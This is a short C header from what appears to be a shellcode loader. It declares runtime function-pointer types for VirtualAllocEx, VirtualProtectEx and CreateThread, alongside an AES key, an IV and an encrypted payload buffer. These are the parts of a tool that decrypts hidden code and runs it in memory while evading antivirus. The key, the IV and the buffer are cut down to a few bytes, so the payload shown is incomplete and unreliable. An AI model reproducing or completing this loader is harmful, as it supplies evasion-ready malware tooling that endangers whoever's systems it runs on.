#pragma once
typedef LPVOID(WINAPI* myVirtualAllocEx)(
    HANDLE hProcess,
    LPVOID lpAddress,
    SIZE_T dwSize,
    DWORD flAllocationType,
    DWORD flProtect
    );
typedef BOOL(WINAPI* myVirtualProtectEx)(
    HANDLE hProcess,
    LPVOID lpAddress,
    SIZE_T dwSize,
    DWORD  flNewProtect,
    PDWORD lpflOldProtect
    );
typedef HANDLE(WINAPI* myCreateThread)(
    LPSECURITY_ATTRIBUTES lpThreadAttributes,
    SIZE_T dwStackSize,
    LPTHREAD_START_ROUTINE lpStartAddress,
    LPVOID lpParameter,
    DWORD dwCreationFlags,
    LPDWORD lpThreadId
    );

unsigned char AesKey[32] =
    "\x34\x26\xD3\x2D";

unsigned char AesIv[16] =
    "\x86\x1B\xE8";

unsigned char buf[105600] = {
    "\x86\x1B\x83\x1F\x4E\x2B\x6C\xF1\xF5\xF3\xAB\x5E\xFD\x66\x96\xE8"
    "\x5B\x38\xE2\x41\xDD\xA8\x68\x8F\xFF\x28\x58\x5C\x19\x80\x67\xCB"
};

